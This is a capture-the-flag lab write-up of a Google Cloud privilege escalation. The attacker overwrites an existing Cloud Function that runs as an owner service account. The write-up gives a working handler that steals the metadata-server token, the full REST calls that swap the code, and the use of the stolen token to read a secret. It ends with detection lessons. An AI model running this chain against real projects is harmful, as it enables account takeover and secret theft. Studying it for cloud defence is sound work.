# Solution: Gen2 Cloud Function Code Update to Existing Admin SA

The create-a-function attack against Cloud Functions is well-documented at this point. What gets less attention is the subtler variant: you don't need to create anything. If a privileged Cloud Function already exists in the environment -- and one almost always does, because production workloads run as service accounts -- then `cloudfunctions.functions.update` is all you need to turn it from an innocent workload into a credential thief. The SA is already attached. Cloud Build is already configured. The IAM bindings are already in place. You just need to swap what the function does.

This scenario makes that distinction explicit. The victim function has been running as a service account with `roles/owner` since Terraform deployed the lab. It serves a hello-world response handler. Your starting service account cannot read project secrets, cannot write to Cloud Storage, and cannot do anything particularly interesting on its own. What it can do is replace the function's code -- and that is enough.

There's a second wrinkle that makes this scenario technically distinct from the create variant: the `gcloud` CLI wrapper needs more permissions than the raw Cloud Functions v2 REST API does. Beyond the raw-API required set -- `cloudfunctions.functions.update`, `cloudfunctions.functions.sourceCodeSet`, and `iam.serviceAccounts.actAs` -- `gcloud functions deploy` also requires `cloudfunctions.functions.get` and `resourcemanager.projects.get` (two gcloud-mechanic permissions, granted in a separate custom role in this lab so the split is visible). Specifying `--build-service-account` eliminates the other four preflight permissions `gcloud` would otherwise need. Attackers working with minimal custom-role grants can skip the wrapper entirely and drive the raw API with `curl`.

## The Challenge

You start as `pl-prod-cf002-start`, a service account with no project-level IAM roles of its own. It cannot read Secret Manager secrets, cannot list Compute Engine instances, and cannot interact with Cloud Storage outside its own staging bucket.

What it does have is a set of narrowly-scoped grants: a required custom role at the project level granting `cloudfunctions.functions.update`, `cloudfunctions.functions.sourceCodeSet`, and `run.routes.invoke`; a helpful role granting `cloudfunctions.operations.get` (LRO poll convenience — the technique completes without it), `cloudfunctions.functions.get` and `resourcemanager.projects.get` (gcloud deploy mechanics) plus `iam.serviceAccounts.list`, `iam.serviceAccounts.getIamPolicy`, and `cloudfunctions.functions.list` (recon, so you can find the victim function and the SAs it uses yourself); and `iam.serviceAccounts.actAs` -- via a minimal custom role containing only that permission -- on **two** service accounts: `pl-prod-cf002-target` (the function's runtime identity, which holds `roles/owner`) and `pl-prod-cf002-build` (the function's separate minimal Cloud Build build identity).

Critically, there is already a 2nd-gen Cloud Function deployed in this project -- `pl-cf002-victim-{resource_suffix}` -- that runs as `pl-prod-cf002-target` and builds as `pl-prod-cf002-build`. It serves a benign hello-world handler. Your job is to replace that handler with something that reads the metadata server.

## Reconnaissance

Confirm your starting identity and its limits:

```bash
# Verify who you are
gcloud auth list --filter=status:ACTIVE --format='value(account)'
# pl-prod-cf002-start@<project_id>.iam.gserviceaccount.com

# Confirm you cannot read the flag directly
gcloud secrets versions access latest --secret=pl-gcp-cloudrunservicefunctions-002-flag \
  --impersonate-service-account=pl-prod-cf002-start@<project_id>.iam.gserviceaccount.com
# ERROR: PERMISSION_DENIED
```

Next, look at what service accounts exist and what roles they hold:

```bash
gcloud iam service-accounts list --format='value(email)'

gcloud projects get-iam-policy <project_id> \
  --flatten="bindings[].members" \
  --filter="bindings.members:pl-prod-cf002-target@<project_id>.iam.gserviceaccount.com" \
  --format="table(bindings.role)"
# roles/owner
```

`roles/owner` on `pl-prod-cf002-target`. Now check whether your starting account has any relationship to it:

```bash
gcloud iam service-accounts get-iam-policy \
  pl-prod-cf002-target@<project_id>.iam.gserviceaccount.com \
  --impersonate-service-account=pl-prod-cf002-start@<project_id>.iam.gserviceaccount.com
```

The policy includes a binding granting a minimal custom role (`iam.serviceAccounts.actAs` only) to your starting service account -- and the same role is bound on a second account, `pl-prod-cf002-build`. Those grants mean you're allowed to keep both the runtime target and the build account attached to a function you update. Now look at the existing Cloud Functions in the project:

```bash
gcloud functions list --gen2 \
  --impersonate-service-account=pl-prod-cf002-start@<project_id>.iam.gserviceaccount.com

gcloud functions describe pl-cf002-victim-<resource_suffix> --gen2 --region=<region> \
  --impersonate-service-account=pl-prod-cf002-start@<project_id>.iam.gserviceaccount.com \
  --format="value(serviceConfig.serviceAccountEmail)"
# pl-prod-cf002-target@<project_id>.iam.gserviceaccount.com
```

The existing function is already running as `pl-prod-cf002-target` (and building as `pl-prod-cf002-build`). You don't need to create a new function -- you just need to change what the existing one does.

## Exploitation

The `cloudfunctions.functions.update` grant lets you replace the code of an existing function. Your `actAs` grants on `pl-prod-cf002-target` and `pl-prod-cf002-build` satisfy the checks the PATCH API performs against the function's existing runtime SA **and** build SA -- a gen2 code update re-runs the build and re-checks actAs on both, even though you are changing neither account. And `run.routes.invoke` lets you invoke the result directly via the function's Cloud Run URL using an OIDC identity token.

This walkthrough drives the raw Cloud Functions v2 REST API directly so every permission the attack actually requires is visible as an explicit API call (`gcloud functions deploy` also works -- the demo script's default mode uses it with `--build-service-account`, needing only the two gcloud-mechanic permissions `cloudfunctions.functions.get` and `resourcemanager.projects.get`). You will drive the three-step upload process by hand.

Start by writing your malicious handler. The payload is simple: read the OAuth access token from the metadata server and return it in the HTTP response.

```python
# main.py
import json
import urllib.request

def exfiltrate_token(request):
    metadata_url = (
        "http://metadata.google.internal/computeMetadata/v1/"
        "instance/service-accounts/default/token"
    )
    req = urllib.request.Request(
        metadata_url, headers={"Metadata-Flavor": "Google"}
    )
    with urllib.request.urlopen(req, timeout=5) as response:
        token_data = json.loads(response.read())
    return (json.dumps(token_data), 200, {"Content-Type": "application/json"})
```

Package it alongside a minimal `requirements.txt`:

```bash
mkdir src
# write main.py and requirements.txt (functions-framework==3.*) into src/
cd src && zip -qr ../src.zip . && cd ..
```

Now mint a bearer token for the starting service account and execute the three raw API calls:

```bash
# Mint a bearer token for pl-prod-cf002-start via impersonation
ACCESS_TOKEN=$(gcloud auth print-access-token \
  --impersonate-service-account=pl-prod-cf002-start@<project_id>.iam.gserviceaccount.com)

# Step 1: Request a presigned upload URL (cloudfunctions.functions.sourceCodeSet)
UPLOAD_RESPONSE=$(curl -s -X POST \
  -H "Authorization: Bearer $ACCESS_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{}' \
  "https://cloudfunctions.googleapis.com/v2/projects/<project_id>/locations/<region>/functions:generateUploadUrl")

UPLOAD_URL=$(echo "$UPLOAD_RESPONSE" | jq -r '.uploadUrl')
UPLOAD_BUCKET=$(echo "$UPLOAD_RESPONSE" | jq -r '.storageSource.bucket')
UPLOAD_OBJ=$(echo "$UPLOAD_RESPONSE" | jq -r '.storageSource.object')

# Step 2: Upload the malicious source zip to the presigned URL
curl -s -o /dev/null -w "%{http_code}" -X PUT \
  -H "Content-Type: application/zip" \
  --data-binary "@src.zip" \
  "$UPLOAD_URL"
# 200

# Step 3: PATCH the function -- replace code and entry point, leave the SA alone
curl -s -X PATCH \
  -H "Authorization: Bearer $ACCESS_TOKEN" \
  -H "Content-Type: application/json" \
  "https://cloudfunctions.googleapis.com/v2/projects/<project_id>/locations/<region>/functions/pl-cf002-victim-<resource_suffix>?updateMask=buildConfig.source,buildConfig.entryPoint" \
  -d "{
    \"buildConfig\": {
      \"entryPoint\": \"exfiltrate_token\",
      \"source\": {
        \"storageSource\": {
          \"bucket\": \"$UPLOAD_BUCKET\",
          \"object\": \"$UPLOAD_OBJ\"
        }
      }
    }
  }"
```

The PATCH call returns a long-running operation. Cloud Build compiles and deploys the new code; this typically takes one to three minutes. Poll until the function is back to `ACTIVE`:

```bash
# Poll until ACTIVE with the updated entry point
gcloud functions describe pl-cf002-victim-<resource_suffix> \
  --gen2 --region=<region> \
  --impersonate-service-account=pl-prod-cf002-start@<project_id>.iam.gserviceaccount.com \
  --format="value(state,buildConfig.entryPoint)"
# ACTIVE  exfiltrate_token
```

Now invoke the updated function. You cannot use `gcloud functions call` here either -- it mishandles OIDC token forwarding for gen2 HTTP-triggered functions when combined with SA impersonation. Use a direct curl invocation with an OIDC identity token instead:

```bash
FUNCTION_URL=$(gcloud functions describe pl-cf002-victim-<resource_suffix> \
  --gen2 --region=<region> \
  --impersonate-service-account=pl-prod-cf002-start@<project_id>.iam.gserviceaccount.com \
  --format="value(serviceConfig.uri)")

ID_TOKEN=$(gcloud auth print-identity-token \
  --impersonate-service-account=pl-prod-cf002-start@<project_id>.iam.gserviceaccount.com \
  --audiences="$FUNCTION_URL")

FUNCTION_BODY=$(curl -sS -H "Authorization: Bearer $ID_TOKEN" "$FUNCTION_URL")
EXFILTRATED_TOKEN=$(echo "$FUNCTION_BODY" | jq -r '.access_token')
```

The response body is a JSON object containing `access_token` -- a short-lived OAuth 2.0 bearer token minted for `pl-prod-cf002-target` by its own metadata server.

## Verification

Confirm the token belongs to the target service account:

```bash
curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=$EXFILTRATED_TOKEN" \
  | jq -r '.email'
# pl-prod-cf002-target@<project_id>.iam.gserviceaccount.com
```

Then confirm the `roles/owner` write access by patching a project label and reading it back:

```bash
curl -s -X PATCH \
  -H "Authorization: Bearer $EXFILTRATED_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"labels": {"pl-privesc-verified": "true"}}' \
  "https://cloudresourcemanager.googleapis.com/v1/projects/<project_id>?updateMask=labels" \
  | jq -r '.name'
# projects/<project_id>
```

The label write succeeds. Your starting account, operating alone, would have been denied that call.

## Capture the Flag

The CTF flag is stored as the latest version of a Secret Manager secret (`pl-gcp-cloudrunservicefunctions-002-flag`). The target service account holds `roles/owner` on the project, which natively includes `secretmanager.versions.access` -- no separate secret-level grant exists, so controlling the target service account is sufficient to read the flag.

Use the exfiltrated bearer token against the Secret Manager REST API:

```bash
SECRET_RESPONSE=$(curl -s \
  -H "Authorization: Bearer $EXFILTRATED_TOKEN" \
  "https://secretmanager.googleapis.com/v1/projects/<project_id>/secrets/pl-gcp-cloudrunservicefunctions-002-flag/versions/latest:access")

echo "$SECRET_RESPONSE" | jq -r '.payload.data' | openssl base64 -d -A
```

The Secret Manager API returns the secret payload base64-encoded in `payload.data`. Decoding it reveals the flag.

This works for the same reason the project label write did: the bearer token authenticates as `pl-prod-cf002-target`, which carries the project-wide `roles/owner` permissions (including `secretmanager.versions.access`). The token is not a gcloud impersonation session and cannot be passed to `--impersonate-service-account` for interactive CLI commands -- but it is a fully valid OAuth bearer token for any direct REST API call.

## What Happened

You escalated from a service account with zero project-level permissions to one holding `roles/owner` -- and from there to a project secret -- by replacing the source code of a Cloud Function that was already running as a privileged identity. No new function was created. No IAM bindings were modified. Neither the runtime nor the build service account changed -- but the update re-checked `actAs` on both, which is why you needed the grant on each. The only change was the handler code, and Cloud Build took care of the rest.

This attack is harder to detect than the create variant precisely because it looks like normal CI/CD activity: code updates to existing functions are routine. The signal is not the update itself -- it's the mismatch between the caller's own permissions and the permissions held by the function's runtime SA. A developer account with `cloudfunctions.functions.update` on a function that runs as an admin SA is a standing misconfiguration that exists whether or not anyone ever exploits it.

The second lesson here is that gcloud's extra mechanic permissions are not a security control -- they are a usability feature. The raw API does the same thing with fewer required permissions. Scoping a custom role to the gcloud-required set does not prevent the attack; it prevents the gcloud wrapper. A motivated attacker switches to `curl` and continues.
